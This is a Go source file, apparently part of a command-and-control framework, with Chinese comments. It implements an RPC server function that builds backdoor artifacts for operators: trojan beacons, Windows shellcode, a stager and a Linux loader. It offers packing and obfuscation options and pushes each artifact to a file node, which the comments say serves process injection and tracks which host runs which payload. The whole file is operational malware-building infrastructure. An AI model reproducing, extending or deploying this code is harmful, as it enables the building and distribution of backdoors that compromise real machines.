package rpcserver

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"strconv"
	"time"
	"unicode/utf8"

	"xuantong/internal/httpworker/builder"
	"xuantong/pkg/beacondp"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/util"
	"xuantong/sdk/workersdk"
)

const (
	trojanBucket    = "trojan"
	shellcodeBucket = "shellcode"
	// cgoValueKey 是 Builder.Options.CGO 的内部键，不对应菜单选项。
	cgoValueKey = "cgo"
	// transportValueKey 是 Builder.Options.FileTransport 的内部键，
	// 不对应菜单选项（菜单里是「文件传输」互斥组的两个选项）。
	transportValueKey = "file_transport_value"
)

// 默认文件传输方式：WebSocket。
//
// 与菜单里标记的默认项一致——操作员不选时按它编译。
const defaultFileTransport = "ws"

// generatedArtifact 是通用生成路径的中间产物：
// trojan 走 Path（本地文件），shellcode/加载器走 Data（内存文本）。
type generatedArtifact struct {
	Filename           string
	SizeText           string
	SizeBytes          int64
	SHA256             string
	Path               string
	Data               []byte
	ArtifactRole       string
	ShellcodeObjectKey string
	// PayloadSalt 是这份产物的载荷标识（hex 32 字符）：随产物元数据登记到
	// 文件节点，操作员据此回答"这台主机跑的是哪份产物"。
	// stager 不做控制面 v2 握手，恒为空。
	PayloadSalt string
}

// GeneratePayload 按标准菜单键生成载荷并统一落库到 trojan 分区。
//
// 生成路径的约定：
//   - payload/os/arch/编译选项都按菜单键校验，不依赖 master 的值映射；
//   - 所有产物写 trojan 桶并登记后门元数据；
//   - windows/stager 额外写 shellcode 常驻 key，保持 0xB4 与 stage 拉取语义；
//   - 响应不携带下载凭证。
func (s *Server) GeneratePayload(ctx context.Context, req *pb.GeneratePayloadReq) (*pb.GeneratePayloadRsp, error) {
	if s.Builder == nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "节点未配置编译工具链"}, nil
	}
	target, err := resolveFileTarget(req.GetFileworker(), req.GetFileRpcAddr(), req.GetFileMetaJson())
	if err != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: err.Error()}, nil
	}
	// 数据面路由条数必须够用：编译期要写入 RAPI[7]，产物推送要用第 4 条。
	// 少了就提前给出可读错误——否则会走到裸下标访问越界。
	if len(target.meta.Routes) <= routes.IdxStage {
		return &pb.GeneratePayloadRsp{Ok: false, Message: fmt.Sprintf(
			"文件节点 %s 的数据面路由不足（当前 %d 条，至少 %d 条），请升级文件节点并探活一次",
			target.name, len(target.meta.Routes), routes.IdxStage+1)}, nil
	}

	menu, menuMsg := s.builderMenu(req.GetOs(), req.GetArch())
	if !menu.GetAvailable() && menuMsg != "" {
		return &pb.GeneratePayloadRsp{Ok: false, Message: menuMsg}, nil
	}
	payloadOpt := workersdk.FindPayloadOption(menu, req.GetPayload())
	if payloadOpt == nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "不支持的载荷类型：" + req.GetPayload()}, nil
	}
	if !payloadOpt.GetEnabled() {
		msg := "载荷不可用：" + req.GetPayload()
		if payloadOpt.GetDisabledReason() != "" {
			msg += "（" + payloadOpt.GetDisabledReason() + "）"
		}
		return &pb.GeneratePayloadRsp{Ok: false, Message: msg}, nil
	}

	// 互斥单选组：同组至多选一项（如「文件传输·HTTP / 文件传输·WebSocket」）。
	if err := workersdk.ValidateExclusiveSelection(menu, req.GetCompileOptions()); err != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: err.Error()}, nil
	}
	for _, key := range req.GetCompileOptions() {
		opt := workersdk.FindCompileOption(menu, key)
		if opt == nil {
			return &pb.GeneratePayloadRsp{Ok: false, Message: "未知的编译选项：" + key}, nil
		}
		if !opt.GetEnabled() {
			msg := "编译选项不可用：" + key
			if opt.GetDisabledReason() != "" {
				msg += "（" + opt.GetDisabledReason() + "）"
			}
			return &pb.GeneratePayloadRsp{Ok: false, Message: msg}, nil
		}
	}
	if req.GetSpecialParams() != "" {
		if !menu.GetSpecialParams().GetEnabled() {
			return &pb.GeneratePayloadRsp{Ok: false, Message: "当前监听器不支持特殊参数"}, nil
		}
		if maxLen := int(menu.GetSpecialParams().GetMaxLength()); maxLen > 0 &&
			utf8.RuneCountInString(req.GetSpecialParams()) > maxLen {
			return &pb.GeneratePayloadRsp{Ok: false, Message: fmt.Sprintf("特殊参数超过长度上限（%d 字符）", maxLen)}, nil
		}
	}

	osName, arch := menu.GetOs(), menu.GetArch()
	options := compileOptionValues(req.GetCompileOptions())

	// 编译锁与状态还原都必须走 defer：编译链路上任何 panic（模板拷贝、
	// donut 转换、外部工具异常）都会被 gRPC 的 panic 兜底拦截器接住、
	// 进程不崩，但此前锁不会释放——该监听器的后门生成功能直到重启节点为止
	// 完全不可用，且 builder 的控制面/数据面地址会停在失败请求的目标值上。
	s.buildMu.Lock()
	defer s.buildMu.Unlock()
	restoreControl := s.Builder.WithControlPlane(s.publicAddr())
	defer restoreControl()
	restore := s.Builder.WithDataPlane(target.meta.PublicAddrBeacon, target.meta.Routes, req.GetYun())
	defer restore()
	gen := s.GenerateArtifact
	if gen == nil {
		gen = s.generateBuiltinArtifact
	}
	out, err := gen(ctx, req.GetPayload(), osName, arch, req.GetOperator(), options)

	if err != nil {
		s.log("/http_bind_worker/payload", "生成载荷失败！"+err.Error())
		return &pb.GeneratePayloadRsp{Ok: false, Message: "生成失败：" + err.Error()}, nil
	}
	if out == nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "生成失败：未产出载荷"}, nil
	}
	if out.Path != "" {
		defer os.Remove(out.Path)
	}

	// 产物推送：master 下发的一次性凭据 + 文件节点数据面地址。
	// 监听器节点不持有文件节点的接入密钥，只能凭这把一次性凭据推一个对象。
	grants := req.GetPushGrants()
	if grants.GetTrojanCredential() == "" {
		err := "master 未下发产物推送凭据"
		s.log("/http_bind_worker/payload", err)
		return &pb.GeneratePayloadRsp{Ok: false, Message: err}, nil
	}
	pushRoute := target.meta.Routes[routes.IdxHTTPPush]
	if pushRoute == "" {
		err := "文件节点未提供数据面推送路由"
		s.log("/http_bind_worker/payload", err)
		return &pb.GeneratePayloadRsp{Ok: false, Message: err}, nil
	}
	data, err := artifactBytes(out)
	if err != nil {
		s.log("/http_bind_worker/payload", "读取产物失败！"+err.Error())
		return &pb.GeneratePayloadRsp{Ok: false, Message: "读取产物失败：" + err.Error()}, nil
	}
	fctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()
	// 产物落文件节点的后门产物分区：对象 key 由文件节点生成，
	// 元数据（operator|arch|payload_salt）随上传一并登记。
	key, err := beacondp.Push(fctx, beacondp.PushOptions{
		Addr:       grants.GetBeaconAddr(),
		Route:      pushRoute,
		Credential: grants.GetTrojanCredential(),
		Filename:   out.Filename,
		Data:       data,
		Extra:      req.GetOperator() + "|" + arch + "|" + out.PayloadSalt,
	})
	if err != nil {
		s.log("/http_bind_worker/payload", "推送产物失败！"+err.Error())
		return &pb.GeneratePayloadRsp{Ok: false, Message: "推送产物到文件节点失败：" + err.Error()}, nil
	}
	// 常驻载荷（shellcode）：凭据绑死了目标对象 key，进程注入与克隆链路按 key 直取。
	// 落点由凭据决定：生成器流程绑常驻 key，注入流程绑中转分区下的独立 key，
	// 因此这里回填的是**本次实际落地**的对象 key。
	shellcodeKey := ""
	if out.ArtifactRole != "" && out.ShellcodeObjectKey != "" {
		if grants.GetShellcodeCredential() == "" {
			err := "master 未下发常驻载荷推送凭据"
			s.log("/http_bind_worker/payload", err)
			return &pb.GeneratePayloadRsp{Ok: false, Message: err}, nil
		}
		landed, err := beacondp.Push(fctx, beacondp.PushOptions{
			Addr:       grants.GetBeaconAddr(),
			Route:      pushRoute,
			Credential: grants.GetShellcodeCredential(),
			Filename:   out.Filename,
			Data:       data,
		})
		if err != nil {
			s.log("/http_bind_worker/payload", "推送常驻载荷失败！"+err.Error())
			return &pb.GeneratePayloadRsp{Ok: false, Message: "推送常驻载荷到文件节点失败：" + err.Error()}, nil
		}
		shellcodeKey = landed
	}
	if shellcodeKey == "" {
		shellcodeKey = out.ShellcodeObjectKey
	}

	return &pb.GeneratePayloadRsp{
		Ok:                 true,
		Message:            "生成成功！",
		Payload:            req.GetPayload(),
		Filename:           out.Filename,
		ObjectKey:          key,
		ShellcodeObjectKey: shellcodeKey,
		Size:               out.SizeText,
		SizeBytes:          out.SizeBytes,
		Sha256:             out.SHA256,
		ArtifactRole:       out.ArtifactRole,
	}, nil
}

// artifactBytes 取出产物的字节内容（编译产物落文件，shellcode 常驻内存）。
func artifactBytes(out *generatedArtifact) ([]byte, error) {
	if out.Data != nil {
		return out.Data, nil
	}
	if out.Path != "" {
		return os.ReadFile(out.Path)
	}
	return nil, fmt.Errorf("产物内容为空")
}

// generateBuiltinArtifact 调用真实 Builder 生成内置载荷。
// 调用方必须已持有 buildMu 并完成控制面/数据面临时改写。
func (s *Server) generateBuiltinArtifact(_ context.Context, payload, osName, arch, operator string, options map[string]string) (*generatedArtifact, error) {
	switch payload {
	case PayloadTrojan:
		art, err := s.Builder.Beacons(builder.Options{
			OS:            osName,
			Arch:          arch,
			FileTransport: options[transportValueKey],
			UPX:           options[OptionUPX],
			CGO:           options[cgoValueKey],
			Garble:        options[OptionGarble],
			LegacyWin:     options[OptionLegacyWindows],
			Operator:      operator,
		})
		if err != nil {
			return nil, err
		}
		size, sum, err := fileSizeSHA256(art.Path)
		if err != nil {
			_ = os.Remove(art.Path)
			return nil, err
		}
		return &generatedArtifact{
			Filename: art.Filename, SizeText: art.Size, SizeBytes: size, SHA256: sum, Path: art.Path,
			PayloadSalt: art.PayloadSalt,
		}, nil
	case PayloadWindowsShellcode:
		out, err := s.Builder.ShellcodeWindows()
		if err != nil {
			return nil, err
		}
		return shellcodeArtifact(out, "windows_shellcode", "windows", "windows", ".hex"), nil
	case PayloadStager:
		out, err := s.Builder.ShellcodeStager()
		if err != nil {
			return nil, err
		}
		return shellcodeArtifact(out, "stager", "stager", "stager", ".hex"), nil
	case PayloadLinuxLoader:
		out, err := s.Builder.ShellcodeLinux()
		if err != nil {
			return nil, err
		}
		return shellcodeArtifact(out, "linux_loader", "", "", ".pl"), nil
	default:
		return nil, fmt.Errorf("不支持的载荷类型：%s", payload)
	}
}

func shellcodeArtifact(out *builder.Shellcode, prefix, role, residentKey, ext string) *generatedArtifact {
	sum := sha256.Sum256(out.Data)
	return &generatedArtifact{
		Filename:           prefix + "-" + strconv.FormatInt(time.Now().UnixNano(), 10) + ext,
		SizeText:           util.FormatFileSize(int64(len(out.Data))),
		SizeBytes:          int64(len(out.Data)),
		SHA256:             hex.EncodeToString(sum[:]),
		Data:               out.Data,
		ArtifactRole:       role,
		ShellcodeObjectKey: residentKey,
		PayloadSalt:        out.PayloadSalt,
	}
}

// compileOptionValues 把选中的编译选项键映射成 Builder 需要的 yes/no 值。
func compileOptionValues(selected []string) map[string]string {
	chosen := make(map[string]bool, len(selected))
	for _, key := range selected {
		chosen[key] = true
	}
	yesNo := func(key string) string {
		if chosen[key] {
			return "yes"
		}
		return "no"
	}
	cgo := "1"
	if chosen[OptionNoCGO] {
		cgo = "0"
	}
	// 文件传输方式：互斥组里选中的那一个；都没选时按菜单默认项。
	transport := defaultFileTransport
	if chosen[OptionTransportHTTP] {
		transport = "http"
	} else if chosen[OptionTransportWS] {
		transport = "ws"
	}
	values := map[string]string{
		OptionUPX:         yesNo(OptionUPX),
		OptionGarble:      yesNo(OptionGarble),
		transportValueKey: transport,
		cgoValueKey:       cgo,
	}
	// 旧系统兼容：只有显式勾选才写 "yes"。**不写 "no"**——空值表示"按节点
	// 配置的 legacy_windows 默认"，这样 API 调用方不传该选项时仍能继承
	// 节点的老系统策略；显式勾选则强制走旧版工具链。
	if chosen[OptionLegacyWindows] {
		values[OptionLegacyWindows] = "yes"
	}
	return values
}

// fileSizeSHA256 计算本地文件的大小与 SHA256。
func fileSizeSHA256(path string) (int64, string, error) {
	f, err := os.Open(path)
	if err != nil {
		return 0, "", err
	}
	defer f.Close()
	h := sha256.New()
	n, err := io.Copy(h, f)
	if err != nil {
		return 0, "", err
	}
	return n, hex.EncodeToString(h.Sum(nil)), nil
}
